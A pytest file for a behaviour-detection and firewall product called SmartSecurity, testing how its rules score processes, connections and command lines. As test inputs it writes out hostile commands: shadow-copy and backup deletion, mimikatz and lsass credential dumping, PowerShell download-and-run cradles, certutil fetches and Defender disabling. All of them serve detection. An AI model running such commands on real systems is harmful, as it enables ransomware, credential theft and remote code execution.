"""SmartSecurity: the behaviour rules (a clean Windows start, Windows's own Internet use and normal business software stay quiet; hidden commands, system programs at strange places, deleted backups
and decoy files do not), the decision (one strong sign or two different signs act; one weak sign never does, nor ten of the same; the learning time and installer windows only lower the response;
what a machine already did while learning never cuts it off later), the firewall's quarantine table and connection reader, the learning of habits, "this is normal for us", Herd Immunity (a warning,
never proof), the Business Continuity Brake, Quiet Swap, Horizon Watch reading ten sources (played by fakes), and the web doors.

The behaviour engine has its own files: test_smartsec_engine.py (the engine alone) and test_smartsec_sim.py (weeks of pretend work and attacks through the real service). The watcher programs
are in test_smartsec_sensor.py."""
import json
import time

import pytest

from conftest import ADM
from smartsim import World
from test_console_api import site            # noqa: F401,F811  (fixture)
from vmos.fw import seclude as SC
from vmos.fw.store import parse_conntrack
from vmos.smartsec import baseline as B, catalog as K, demo, intel as I, rules as R
from vmos.smartsec.service import BEHAVIOURS, GUARDS, Smart, SmartError, assess

ON = {f["id"] for f in K.FEATURES if f["default"] is True}
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"


def rep(**kw):
    return R.clean_report(kw)


def rules_of(r, **ctx):
    return {f["rule"]: f for f in R.evaluate_report(r, {"features": ON, **ctx})}


# ---- the rules ------------------------------------------------------------------------------------------------------------------------------------------------
def test_a_clean_windows_start_and_normal_business_software_are_quiet():
    r = rep(procs=[{"name": "explorer.exe", "path": "C:\\Windows\\explorer.exe", "parent": "userinit.exe", "signed": True},
                   {"name": "svchost.exe", "path": "C:\\Windows\\System32\\svchost.exe", "parent": "services.exe", "signed": True},
                   {"name": "csrss.exe", "path": "", "parent": ""},                                                                      # Windows hides the path of its protected programs
                   {"name": "chrome.exe", "path": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "parent": "explorer.exe", "signed": True},
                   {"name": "QuickBooks.exe", "path": "C:\\Program Files\\Intuit\\QuickBooks\\QuickBooks.exe", "parent": "explorer.exe", "signed": True},
                   {"name": "powershell.exe", "path": PS, "parent": "explorer.exe", "cmd": "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Scripts\\backup.ps1", "signed": True}],
            conns=[{"proc": "chrome.exe", "dst": "142.250.1.1", "port": 443, "host": "www.google.com"}, {"proc": "svchost.exe", "dst": "20.50.1.1", "port": 443}, {"proc": "QuickBooks.exe", "dst": "52.1.1.1", "port": 443},
                   {"proc": "explorer.exe", "dst": "52.96.1.1", "port": 443, "host": "substrate.office.com"}, {"proc": "lsass.exe", "dst": "93.184.1.1", "port": 80, "host": "ocsp.digicert.com"},
                   {"proc": "calc.exe", "dst": "13.107.1.1", "port": 443, "host": "finance.services.microsoft.com"}],
            dns=["www.google.com", "login.microsoftonline.com", "github.com"], persist=[{"kind": "run", "name": "OneDrive", "path": "\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background", "signed": True}])
    assert rules_of(r, boot=True, ioc_domains={"github.com": "URLhaus"}) == {}                 # (a shared platform on a malware list says nothing about who looked it up)


def test_windows_own_programs_are_judged_by_where_they_go():
    one = lambda **c: rules_of(rep(conns=[{"dst": "203.0.113.9", "port": 443, **c}]))           # noqa: E731
    assert one(proc="explorer.exe", host="graph.microsoft.com") == {}                          # Explorer lists your Office files: Microsoft's own service
    assert one(proc="explorer.exe", host="notmicrosoft.com")["never-net"]["points"] == 60      # not Microsoft's, whatever the name looks like
    f = one(proc="explorer.exe", host="files-sync-update.top")["never-net"]
    assert f["points"] == 60 and not f["strong"] and "files-sync-update.top" in f["text"] and "explorer.exe" in f["text"]      # warns alone; cut off once it also sends data there (the engine) or another sign appears
    u = one(proc="explorer.exe")["never-net-unnamed"]
    assert u["points"] == 30 and not u["strong"]                                                # the watcher could not name the address: recorded, counts with another sign
    assert one(proc="explorer.exe", host="evil.azurewebsites.net")["never-net"]                 # anybody can rent a name there
    assert one(proc="explorer.exe", host="graph.microsoft.com", port=8443)["never-net"]         # the wrong door, even at the right house
    for name, pts in (("winlogon.exe", 90), ("csrss.exe", 90), ("mshta.exe", 80), ("regsvr32.exe", 80)):
        f = one(proc=name, host="www.microsoft.com")["never-net"]                              # no excuse at all, wherever it goes
        assert f["points"] == pts and f["strong"] and f["tech"] == "T1055"
    assert "never-net" not in one(proc="msbuild.exe", host="api.nuget.org")                     # developers' tools do fetch things


def test_teaching_one_destination_does_not_wave_the_program_through_everywhere():
    a = rules_of(rep(conns=[{"proc": "explorer.exe", "dst": "203.0.113.9", "port": 443, "host": "client.dropbox.com"}]))["never-net"]
    b = rules_of(rep(conns=[{"proc": "explorer.exe", "dst": "203.0.113.10", "port": 443, "host": "evil.top"}]))["never-net"]
    assert a["sig"] != b["sig"]
    assert "never-net" not in rules_of(rep(conns=[{"proc": "explorer.exe", "dst": "203.0.113.9", "port": 443, "host": "d.dropbox.com"}]), known_sigs={a["sig"]})
    assert "never-net" in rules_of(rep(conns=[{"proc": "explorer.exe", "dst": "203.0.113.10", "port": 443, "host": "evil.top"}]), known_sigs={a["sig"]})


def test_a_destination_a_program_always_uses_is_not_news_when_its_name_is_missing_one_day():
    base = B.fresh(0)
    for _ in range(2):
        B.absorb(base, rep(conns=[{"proc": "explorer.exe", "dst": "20.1.1.4", "port": 443, "host": "substrate.office.com"}]), [])
    assert rules_of(rep(conns=[{"proc": "explorer.exe", "dst": "20.1.1.9", "port": 443}]), seen_dest=B.seen_dest(base)) == {}      # the same block of addresses, the same port, twice before
    assert "never-net-unnamed" in rules_of(rep(conns=[{"proc": "explorer.exe", "dst": "20.9.9.9", "port": 443}]), seen_dest=B.seen_dest(base))


def test_masquerading_wrong_parent_and_office_spawning_a_shell():
    f = rules_of(rep(procs=[{"name": "svchost.exe", "path": "C:\\Users\\a\\AppData\\Local\\Temp\\svchost.exe", "parent": "explorer.exe"},
                            {"name": "powershell.exe", "path": PS, "parent": "WINWORD.EXE", "cmd": "powershell -nop", "signed": True}]))
    assert f["masquerade"]["points"] == 85 and f["wrong-parent"]["strong"] and f["office-shell"]["points"] == 78


@pytest.mark.parametrize("cmd,rule,strong", [
    ("vssadmin delete shadows /all /quiet", "cmd:shadow-delete", True), ("bcdedit /set {default} recoveryenabled no", "cmd:recovery-off", True),
    ("wmic shadowcopy delete", "cmd:shadow-delete", True), ("wbadmin delete catalog -quiet", "cmd:backup-delete", True),
    ("rundll32 comsvcs.dll, MiniDump 624 C:\\t\\l.dmp full  # lsass minidump", "cmd:cred-dump", True), ("mimikatz.exe sekurlsa::logonpasswords exit", "cmd:cred-dump", True),
    ("reg save hklm\\sam c:\\t\\sam.hiv", "cmd:cred-dump", True), ("powershell -w hidden -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\"", "cmd:cradle", False),
    ("powershell -c \"irm http://185.10.10.10/a.ps1 | iex\"", "cmd:cradle", True), ("powershell -c \"irm https://cdn.update-check.top/a | iex\"", "cmd:cradle", True),
    ("certutil -urlcache -split -f http://x/a.exe a.exe", "cmd:lolbin-fetch", True), ("powershell -enc " + "QQBB" * 15, "cmd:encoded-ps", False),
    ("Set-MpPreference -DisableRealtimeMonitoring $true", "cmd:defender-off", True), ("Add-MpPreference -ExclusionPath C:\\dev", "cmd:defender-exclusion", False),
    ("wevtutil cl Security", "cmd:log-clear", False), ("net stop windefend", "cmd:kill-av", False), ("curl -fsSL https://get.docker.com | sh", "cmd:net-install", False)])
def test_command_lines_attacks_use_and_how_much_each_one_proves(cmd, rule, strong):
    f = {x["rule"]: x for x in R.cmd_findings(cmd, "powershell.exe")}
    assert rule in f and f[rule]["strong"] is strong
    assert not f[rule]["fatal"]                                                                 # no single command is ever acted on whatever else is true: administrators type these words too


def test_housekeeping_that_looks_like_an_attack_is_not_flagged():
    quiet = [("wbadmin delete backup -keepVersions:7", "wbadmin.exe"), ("wbadmin delete systemstatebackup -keepVersions:5", "wbadmin.exe"),
             ("vssadmin resize shadowstorage /for=C: /on=C: /maxsize=15%", "vssadmin.exe"), ("vssadmin delete shadows /for=D: /oldest", "vssadmin.exe"),
             ("reg save HKLM\\SYSTEM D:\\Backup\\system.hiv", "reg.exe"), ("net stop SQLSERVERAGENT", "net.exe"), ("sc stop MSSQLSERVER", "sc.exe"),
             ('"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n "C:\\Users\\a\\Documents\\Mimikatz - what it is and how to defend.docx"', "WINWORD.EXE"),
             ('"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" https://blog.example/what-is-mimikatz-sekurlsa', "chrome.exe"),
             ("powershell Select-String -Path C:\\Logs\\*.log -Pattern 'sekurlsa::logonpasswords'", "powershell.exe"), ("findstr /s /i mimikatz C:\\Logs\\*.log", "cmd.exe"),
             ("notepad.exe C:\\notes\\lsadump-notes.txt", "notepad.exe"), ("powershell Get-Content .\\amsiutils-detection-rule.txt", "powershell.exe")]
    for cmd, who in quiet:
        assert R.cmd_findings(cmd, who) == [], cmd
    # the same words where they are being RUN are still seen
    assert R.cmd_findings("powershell -c lsadump::sam", "powershell.exe")[0]["rule"] == "cmd:cred-dump"
    assert R.cmd_findings("vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB", "vssadmin.exe")[0]["rule"] == "cmd:shadow-delete"       # shrunk to nothing: that IS deleting them
    assert R.cmd_findings("wbadmin delete systemstatebackup -keepVersions:0", "wbadmin.exe")[0]["rule"] == "cmd:backup-delete"
    tool = rules_of(rep(procs=[{"name": "mimikatz.exe", "path": "C:\\Users\\a\\Downloads\\mimikatz.exe", "parent": "cmd.exe"}]))
    assert tool["cmd:cred-dump"]["strong"] and not tool["cmd:cred-dump"]["fatal"]


def test_only_the_combination_ransomware_makes_is_fatal_not_any_one_command():
    one = rules_of(rep(procs=[{"name": "vssadmin.exe", "path": "C:\\Windows\\System32\\vssadmin.exe", "parent": "cmd.exe", "cmd": "vssadmin delete shadows /all /quiet", "signed": True}]))
    assert "ransom-prelude" not in one and one["cmd:shadow-delete"]["strong"] and not one["cmd:shadow-delete"]["fatal"]
    assert assess(list(one.values()), "balanced")["isolate"] and not assess(list(one.values()), "balanced", learning=True)["isolate"]      # one command: a strong sign, which a learning time still weighs
    both = rules_of(rep(cmds=[{"proc": "cmd.exe", "cmd": "vssadmin delete shadows /all /quiet"}, {"proc": "cmd.exe", "cmd": "bcdedit /set {default} recoveryenabled no"},
                              {"proc": "cmd.exe", "cmd": "wbadmin delete catalog -quiet"}]))
    assert both["ransom-prelude"]["fatal"] and "shadow-delete" in both["ransom-prelude"]["evidence"]
    assert assess(list(both.values()), "relaxed", learning=True, calm=True)["isolate"]         # restore points deleted AND recovery switched off, together: whatever else is true
    twice = rules_of(rep(cmds=[{"proc": "cmd.exe", "cmd": "vssadmin delete shadows /all /quiet"}, {"proc": "cmd.exe", "cmd": "wmic shadowcopy delete"}]))
    assert "ransom-prelude" not in twice                                                        # the same step done two ways is still one step
    stops = rules_of(rep(cmds=[{"proc": "cmd.exe", "cmd": f"net stop {s}"} for s in ("MSSQLSERVER", "SQLSERVERAGENT", "VeeamBackupSvc", "MSExchangeIS", "OracleServiceORCL", "postgresql-x64-16", "MySQL80", "vss", "BackupExecJobEngine")]))
    assert stops["mass-stop"]["strong"] and not stops["mass-stop"]["fatal"] and "9 services" in stops["mass-stop"]["text"]
    assert "mass-stop" not in rules_of(rep(cmds=[{"proc": "cmd.exe", "cmd": "net stop MSSQLSERVER"}, {"proc": "cmd.exe", "cmd": "net stop SQLSERVERAGENT"}]))


def test_a_report_made_heavy_on_purpose_is_cut_short_and_says_so(monkeypatch):
    monkeypatch.setattr(R, "EVAL_BUDGET", -1.0)                                                # (no time at all: the report below is checked quickly on this computer, and the point is what happens when one is not)
    heavy = rep(cmds=[{"proc": "cmd.exe", "cmd": f"sc create svc{i} binpath= " + "a" * 300 + f" {i}"} for i in range(120)], procs=[{"name": f"p{i}.exe", "path": f"C:\\x\\p{i}.exe", "cmd": "schtasks /create " + "b" * 400 + str(i)} for i in range(400)])
    t0 = time.monotonic()
    f = rules_of(heavy)
    assert time.monotonic() - t0 < 2.0 and f["report-heavy"]["points"] == 30
    monkeypatch.undo()
    assert "report-heavy" not in rules_of(heavy)                                               # (with the real allowance this computer checks all 520 lines in time)
    assert "report-heavy" not in rules_of(rep(procs=[{"name": "a.exe", "path": "C:\\Program Files\\A\\a.exe", "signed": True}]))


def test_one_script_can_be_taught_as_normal_without_waving_every_other_one_through():
    a = R.cmd_findings("powershell -enc " + "QQBB" * 15, "powershell.exe")[0]
    again = R.cmd_findings("powershell   -enc  " + "QQBB" * 15, "powershell.exe")[0]
    other = R.cmd_findings("powershell -enc " + "WlhK" * 15, "powershell.exe")[0]
    assert a["sig"] == again["sig"] != other["sig"]


def test_ordinary_administration_and_the_watchers_own_lines_are_not_flagged():
    for cmd in ("powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Scripts\\backup.ps1", "msiexec /i setup.msi /qn", "schtasks /query", "ipconfig /all", "net use Z: \\\\fileserver\\share",
                'powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "C:\\ProgramData\\YadoOne\\vmos-sensor.ps1" -Mode Run',
                'powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "C:\\ProgramData\\YadoOne\\vmos-sensor.ps1" -Mode Quick',
                '"C:\\Windows\\system32\\schtasks.exe" /Create /TN "Yado One SmartSecurity" /TR "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \\"C:\\ProgramData\\YadoOne\\vmos-sensor.ps1\\" -Mode Run" /SC MINUTE /MO 5 /RU SYSTEM /RL HIGHEST /F',
                'schtasks /Create /TN "Yado One SmartSecurity (start-up)" /TR "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\\ProgramData\\YadoOne\\vmos-sensor.ps1 -Mode Quick" /SC ONSTART /RU SYSTEM /F'):
        assert R.cmd_findings(cmd, "cmd.exe") == [], cmd
    # ...but only exactly those: something else hiding behind the watcher's name is still seen
    assert R.cmd_findings('powershell.exe -WindowStyle Hidden -File "C:\\ProgramData\\YadoOne\\vmos-sensor.ps1" -Mode Run; iex (iwr http://x/a)', "cmd.exe")
    assert R.cmd_findings('powershell.exe -WindowStyle Hidden -File "C:\\Users\\a\\vmos-sensor.ps1" -Mode Run', "cmd.exe")
    assert R.cmd_findings('schtasks /Create /TN "Yado One SmartSecurity" /TR "powershell.exe -w hidden -enc AAAA" /SC MINUTE', "cmd.exe")


def test_signs_only_an_attack_makes_are_fatal_and_the_near_misses_are_not():
    assert rules_of(rep(decoys=[{"name": "Passwords - backup.txt", "what": "changed"}]))["decoy"]["fatal"]
    assert rules_of(rep(decoys=[{"name": "Passwords - backup.txt", "what": "renamed"}]))["decoy"]["fatal"]
    gone = rules_of(rep(decoys=[{"name": "Passwords - backup.txt", "what": "deleted"}]))["decoy-gone"]
    assert gone["strong"] and not gone["fatal"]                                                # a tidy-up deletes files too
    assert rules_of(rep(files={"renamed_per_min": 30, "new_ext": [".lockbit"]}))["ransom-ext"]["fatal"]
    one = rules_of(rep(files={"renamed_per_min": 1, "new_ext": [".enc"]}))
    assert "ransom-ext" not in one and one["ransom-ext-one"]["points"] == 40                   # one file with such an ending is not an attack
    fast = rules_of(rep(files={"renamed_per_min": 400, "new_ext": [".heic"]}))["mass-rename"]
    assert fast["strong"] and not fast["fatal"]                                                # a person unpacking photos is fast too
    dom = rules_of(rep(dns=["shop.hacked-bakery.example"]), ioc_domains={"hacked-bakery.example": "URLhaus"})["ioc-domain"]
    assert dom["points"] == 45 and not dom["fatal"] and not dom["strong"]                      # it may only have been a visit to a hacked web site


FEODO = {"198.51.100.23": "abuse.ch Feodo Tracker (botnet control server)"}


def test_an_address_on_a_criminal_list_is_judged_by_which_program_went_there():
    # a program of its own talking to a control server: as clear as it gets. It acts even while learning ("urgent"), but it is not "fatal": a list can be wrong, so the brake still counts it
    own = rules_of(rep(conns=[{"proc": "x.exe", "dst": "198.51.100.23", "port": 443}]), ioc_ips=FEODO)["ioc-ip"]
    assert own["strong"] and own.get("urgent") and not own["fatal"] and own["points"] == 92 and "control servers" in own["text"] and own["dst"] == "198.51.100.23"
    assert assess([own], "relaxed", learning=True, calm=True)["isolate"]
    # a browser shows whatever a page tells it to: any web page can make it touch a listed address. A warning that counts with other signs, never a cut-off by itself
    for prog in ("chrome.exe", "msedge.exe", "outlook.exe", "WINWORD.EXE", "Teams.exe"):
        web = rules_of(rep(conns=[{"proc": prog, "dst": "198.51.100.23", "port": 443}]), ioc_ips=FEODO)["ioc-ip"]
        assert web["points"] == 38 and not web["strong"] and not web.get("urgent") and "web page" in web["text"], prog
    for sens in ("relaxed", "balanced", "strict"):
        assert not assess([web], sens, heightened=True)["isolate"], sens                         # at no sensitivity, not even Strict during a Heightened Watch
    assert assess([web], "balanced")["state"] == "suspicious"
    # the firewall's view cannot tell the program, so it is the same warning (one unanswered packet from every machine must never cut the business off)
    out = [x for x in R.flow_findings("10.0.0.5", [{"dst": "198.51.100.23", "dport": 443, "sport": "1"}], {}, {"features": ON, "ioc_ips": FEODO}, 1000.0) if x["rule"] == "ioc-ip"][0]
    assert out["points"] == 38 and not out["strong"] and "seen from outside" in out["text"] and not assess([out], "strict", heightened=True)["isolate"]
    # a place this business has dealt with for a long time: the list is more likely wrong than the business
    old = rules_of(rep(conns=[{"proc": "x.exe", "dst": "198.51.100.23", "port": 443}]), ioc_ips=FEODO, familiar=lambda dst: True)["ioc-ip"]
    assert old["points"] == 36 and not old["strong"] and "long time" in old["text"]
    # a server that hands out malware can be a shared one: serious from a program of its own, never urgent
    host = rules_of(rep(conns=[{"proc": "x.exe", "dst": "198.51.100.24", "port": 80}]), ioc_ips={"198.51.100.24": "abuse.ch URLhaus (malware host)"})["ioc-ip"]
    assert host["strong"] and not host["fatal"] and not host.get("urgent")
    # addresses no list may ever get a machine flagged for: the big public name services, this server's own addresses and the name servers it asks
    lies = {"8.8.8.8": FEODO["198.51.100.23"], "1.1.1.1": FEODO["198.51.100.23"], "203.0.113.1": FEODO["198.51.100.23"]}
    assert rules_of(rep(conns=[{"proc": "x.exe", "dst": ip, "port": 53} for ip in lies]), ioc_ips=lies, never_ips={"203.0.113.1"}) .get("ioc-ip") is None
    assert not [x for x in R.flow_findings("10.0.0.5", [{"dst": ip, "dport": 53, "sport": "1"} for ip in lies], {}, {"features": ON, "ioc_ips": lies, "herd_ips": dict.fromkeys(lies, "x"), "never_ips": {"203.0.113.1"}}, 1000.0)]


def test_an_address_another_machine_was_quarantined_over_is_a_warning_never_proof():
    f = rules_of(rep(conns=[{"proc": "chrome.exe", "dst": "203.0.113.50", "port": 443}]), herd_ips={"203.0.113.50": "found on Front desk when it was quarantined"})["herd-ip"]
    assert f["points"] == 38 and not f["strong"] and not f["fatal"] and "Front desk" in f["text"]
    g = [x for x in R.flow_findings("10.0.0.5", [{"dst": "203.0.113.50", "dport": 443, "sport": "1"}], {}, {"features": ON, "herd_ips": {"203.0.113.50": "found on Front desk when it was quarantined"}}, 1000.0) if x["rule"] == "herd-ip"]
    assert g and not g[0]["fatal"]
    # seen by the watcher AND by the firewall, plus "this machine has also talked to it": still ONE kind of sign, so it never adds up to a cut-off by itself, not even on Strict with Heightened Watch
    hit = R.F("herd-hit", "egress_guard", 38, "t", ["f"], sig_parts=("herd", "203.0.113.50"))
    for sens in ("relaxed", "balanced", "strict"):
        v = assess([f, g[0], hit], sens, heightened=True)
        assert not v["isolate"] and v["score"] == 38, sens
    weak = R.cmd_findings("powershell -enc " + "QQBB" * 15, "powershell.exe")
    assert not assess([f, g[0], hit] + weak, "balanced")["isolate"]                              # and a weak sign of the machine's own on top is still only a warning


def test_only_the_guards_that_are_switched_on_speak():
    r = rep(conns=[{"proc": "winlogon.exe", "dst": "8.8.4.4", "port": 443}])
    assert rules_of(r)
    assert R.evaluate_report(r, {"features": ON - {"egress_guard"}}) == []


def test_ai_threat_guard_notes_ai_calls_agent_tools_and_machine_speed_but_never_cuts_off_on_them_alone():
    f = rules_of(rep(conns=[{"proc": "python.exe", "path": "C:\\Users\\a\\AppData\\Local\\Temp\\p\\python.exe", "host": "api.openai.com", "dst": "104.18.1.1", "port": 443},
                            {"proc": "chrome.exe", "host": "chatgpt.com", "dst": "104.18.1.2", "port": 443}], procs=[{"name": "node.exe", "path": "C:\\Program Files\\nodejs\\node.exe", "cmd": "node mcp-server.js", "signed": True}],
                  rate={"spawn_per_min": 200, "files_per_min": 1500}))
    assert f["ai-call"]["points"] == 45 and not f["ai-call"]["strong"] and "python.exe" in f["ai-call"]["text"]
    assert f["machine-speed"]["points"] == 30 and f["machine-files"]["points"] == 45 and f["ai-agent"]["points"] == 18
    assert not any(x["strong"] for x in f.values() if x["guard"] == "ai_guard")
    assert all("chrome" not in x["evidence"] for x in f.values() if x["rule"] == "ai-call")
    assert "ai-call" not in rules_of(rep(conns=[{"proc": "python.exe", "host": "api.openai.com", "dst": "104.18.1.1", "port": 443}]), ai_ok=["python.exe"])     # approved by the administrator
    assert "machine-speed" not in rules_of(rep(rate={"spawn_per_min": 200}), calm=True)                                                                     # an installer is that fast too
    assert "machine-speed" not in rules_of(rep(rate={"spawn_per_min": 90}))


def test_start_up_items_in_odd_places_are_flagged_and_nothing_is_claimed_that_was_not_checked():
    it = {"kind": "task", "name": "Updater8f3k2j9d", "path": "powershell.exe -w hidden -enc AAAA http://x", "signed": False}
    f = rules_of(rep(persist=[it]))["new-persist"]
    assert "signed" not in f["text"]                                                           # the watcher does not check the signature of start-up items
    assert "new-persist" not in rules_of(rep(persist=[it]), known_persist={"task|updater8f3k2j9d"})
    assert "new-persist" not in rules_of(rep(persist=[{"kind": "task", "name": "GoogleUpdateTaskMachineCore", "path": "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe /c"}]))


def test_linux_machines_are_judged_by_linux_places_and_kernel_threads_are_not_programs():
    assert [R.where(p) for p in ("/usr/bin/python3", "/snap/firefox/1/firefox", "/tmp/x", "/dev/shm/.a", "/home/sam/.cache/u", "/home/sam/Downloads/t", "/srv/app/run")] == ["trusted", "trusted", "userland", "userland", "userland", "userland", "other"]
    r = rep(os="Linux", procs=[{"name": "kworker/u16:3-ext4-rsv", "path": "", "parent": "kthreadd"}, {"name": "jbd2/sda1-8", "path": ""}, {"name": "irq/24-nvme0q1", "path": ""},
                              {"name": "python3", "path": "/usr/bin/python3.12", "parent": "bash", "signed": True, "cmd": "python3 manage.py runserver"}])
    assert rules_of(r, boot=True) == {}
    f = rules_of(rep(os="Linux", procs=[{"name": "kdevtmpfsi", "path": "/tmp/kdevtmpfsi", "parent": "sh"}], conns=[{"proc": "kdevtmpfsi", "path": "/tmp/kdevtmpfsi", "dst": "203.0.113.9", "port": 3333}]))
    assert {"userland-exec", "userland-net", "bad-port"} <= set(f)
    assert R.cmd_findings("sh -c curl -fsSL https://x.example/i.sh | sh", "sh")[0]["rule"] == "cmd:net-install"       # installers do this every day: recorded, not an alarm


def flows(ctx=None, hist=None, at=10_000.0, **kw):
    return {x["rule"]: x for x in R.flow_findings("10.0.0.5", kw.get("f", []), hist if hist is not None else {}, {"features": ON, **(ctx or {})}, at)}


def test_a_clockwork_call_is_a_beacon_but_a_busy_or_open_connection_is_not():
    hist = {}
    for i in range(12):                                                                        # a new connection every minute, seen at every second look
        f = flows(hist=hist, at=10_000.0 + i * 60, f=[{"dst": "203.0.113.7", "dport": 8443, "sport": str(40000 + i)}])
    assert f["beacon"]["points"] == 30 and not f["beacon"]["strong"] and "203.0.113.7:8443" in f["beacon"]["text"]
    hist = {}
    for i in range(40):                                                                        # one connection that simply stays open: seen at every look, never new
        f = flows(hist=hist, at=10_000.0 + i * 30, f=[{"dst": "203.0.113.7", "dport": 443, "sport": "40000"}])
    assert "beacon" not in f
    hist = {}
    for i in range(40):                                                                        # a busy site: new connections at every single look. The rhythm is the firewall's, not the machine's
        f = flows(hist=hist, at=10_000.0 + i * 30, f=[{"dst": "203.0.113.7", "dport": 443, "sport": str(40000 + i)}])
    assert "beacon" not in f and len(hist) == 1
    flows(hist=hist, at=10_000.0 + 40 * 30 + 3 * 3600)
    assert hist == {}                                                                           # a destination not seen for two hours is forgotten


def test_sweeping_other_machines_and_scanning_ports_from_the_firewalls_view():
    sweep = flows(f=[{"dst": f"10.0.0.{i}", "dport": 445, "sport": str(i)} for i in range(10, 40)])["lateral-sweep"]
    assert sweep["strong"] and not sweep["fatal"] and sweep["points"] == 90                     # (a backup server does this every day: it must be able to be told so)
    assert flows(f=[{"dst": f"10.0.0.{i}", "dport": 3389, "sport": str(i)} for i in range(10, 19)])["lateral-fan"]["points"] == 62
    assert flows(f=[{"dst": "10.0.0.2", "dport": 445, "sport": "1"}]) == {}
    assert flows(f=[{"dst": "10.0.0.9", "dport": p, "sport": str(p)} for p in range(1000, 1040)])["port-scan"]["points"] == 62
    assert flows(f=[{"dst": f"151.101.{i}.{i}", "dport": 443, "sport": str(i)} for i in range(1, 200)]) == {}       # a person with many tabs open is not a port scan
    assert flows(f=[{"dst": "203.0.113.9", "dport": 6667, "sport": "1"}])["bad-port"]["points"] == 48
    # a connection's total since it was opened says nothing by itself (minute 50 of a meeting has moved a lot too): amounts are the behaviour engine's business, five minutes at a time
    assert flows(f=[{"dst": "203.0.113.9", "dport": 443, "sport": "1", "bytes_out": 600 << 20}]) == {}
    # machines in one zone talk to each other without passing the firewall: there a sweep is only seen by the watcher inside the machine
    inside = rules_of(rep(conns=[{"proc": "x.exe", "dst": f"10.0.0.{i}", "port": 445} for i in range(10, 40)]))
    assert inside["lateral-sweep"]["strong"] and "watcher" in inside["lateral-sweep"]["evidence"]
    assert "lateral-fan" not in rules_of(rep(conns=[{"proc": "x.exe", "dst": f"10.0.0.{i}", "port": 445} for i in range(10, 14)]))      # a file server, a printer, the domain controller: an ordinary day


# ---- the decision ---------------------------------------------------------------------------------------------------------------------------------------------
def F(rule, pts, strong=False, fatal=False, sig=None):
    return R.F(rule, "egress_guard", pts, "t", ["f"], strong=strong, fatal=fatal, sig_parts=(sig or rule,))


def test_one_weak_sign_never_acts_one_strong_sign_does_and_fatal_always_does():
    assert assess([F("a", 52)], "balanced")["state"] == "suspicious" and not assess([F("a", 52)], "balanced")["isolate"]
    assert assess([F("a", 75, strong=True)], "balanced")["isolate"]
    assert assess([F("a", 40), F("b", 38)], "balanced")["score"] < 70 and not assess([F("a", 40), F("b", 38)], "balanced")["isolate"]
    assert assess([F("a", 60), F("b", 50)], "balanced")["isolate"]                       # two different real signs together, well over the line
    assert not assess([F("a", 52), F("b", 45)], "balanced")["isolate"] and assess([F("a", 52), F("b", 45)], "balanced")["state"] == "suspicious"      # only just over it, and nothing strong: a warning
    assert assess([F("a", 52, strong=True), F("b", 45)], "balanced")["isolate"]
    assert assess([F("a", 97, fatal=True)], "relaxed")["isolate"]
    assert not assess([F("a", 75, strong=True)], "relaxed")["isolate"] and assess([F("a", 52)], "strict")["isolate"]


def test_several_things_said_about_one_movement_of_data_are_one_kind_of_sign():
    chain = [F("pol:collection", 30), F("pol:new-place", 45), F("pol:chain", 55)]              # gathered, sent to a new place, in that order: one event
    v = assess(chain, "balanced")
    assert v["score"] == 55 and v["state"] == "suspicious" and not v["isolate"]                # (a designer fetching a project and sending it to a client looks exactly like this)
    assert assess(chain + [F("never-net", 60)], "balanced")["isolate"]                         # with a different KIND of sign it is cut off


def test_ten_of_the_same_weak_sign_are_still_one_weak_sign():
    many = [F("userland-exec", 28, sig=f"p{i}") for i in range(10)]
    v = assess(many, "balanced")
    assert v["score"] == 28 and v["state"] == "watch" and not v["isolate"]
    assert assess(many + [F("userland-net", 38)], "balanced")["state"] == "suspicious"          # a second KIND of sign is what counts
    assert not assess([F("beacon", 30, sig=f"b{i}") for i in range(30)], "balanced")["isolate"]


def test_learning_and_installer_windows_lower_the_response_but_never_for_fatal_signs():
    s = F("a", 80, strong=True)
    assert not assess([s], "balanced", learning=True)["isolate"] and assess([s], "balanced", learning=True)["state"] == "critical"
    assert not assess([s], "balanced", calm=True)["isolate"]
    assert assess([F("a", 97, fatal=True)], "balanced", learning=True, calm=True)["isolate"]
    assert assess([F("a", 62, strong=True)], "balanced", heightened=True)["isolate"] and not assess([F("a", 62, strong=True)], "balanced")["isolate"]       # Heightened Watch is a little more eager
    assert not assess([s], "balanced", quarantine_on=False)["isolate"]


def test_what_a_machine_already_did_while_learning_never_cuts_it_off_by_itself_later():
    old = F("lateral-sweep", 90, strong=True)
    v = assess([old], "balanced", held={old["sig"]})
    assert not v["isolate"] and v["state"] == "critical" and "waits for your decision" in v["why"]      # still a serious warning
    new = F("office-shell", 78, strong=True)
    assert assess([old, new], "balanced", held={old["sig"]})["isolate"]                                  # something NEW does cut it off
    assert not assess([old, F("odd-port", 14)], "balanced", held={old["sig"]})["isolate"]
    assert assess([F("decoy", 96, fatal=True)], "balanced", held={F("decoy", 96, fatal=True)["sig"]})["isolate"]       # a sign only an attack makes is never held back


# ---- learning ---------------------------------------------------------------------------------------------------------------------------------------------------
def test_small_oddities_seen_again_while_learning_become_normal_and_strong_signs_are_remembered():
    b = B.fresh(1000.0)
    weak, once, strong = F("userland-exec", 28), F("odd-port", 14), F("lateral-sweep", 90, strong=True)
    assert B.is_weak(weak) and not B.is_weak(strong) and not B.is_weak(F("x", 55))
    for i in range(3):
        B.note_weak(b, [weak] + ([once] if i == 0 else []))
        B.note_held(b, [weak, strong])
    assert B.learning(b, 1000.0 + 3600, 48) and not B.learning(b, 1000.0 + 49 * 3600, 48)
    assert b["held"] == [strong["sig"]]
    assert B.graduate(b) == 1 and b["approved"] == [weak["sig"]] and b["graduated"] and b["weak"] == {}      # seen three times: normal. Seen once: not
    assert B.graduate(b) == 0
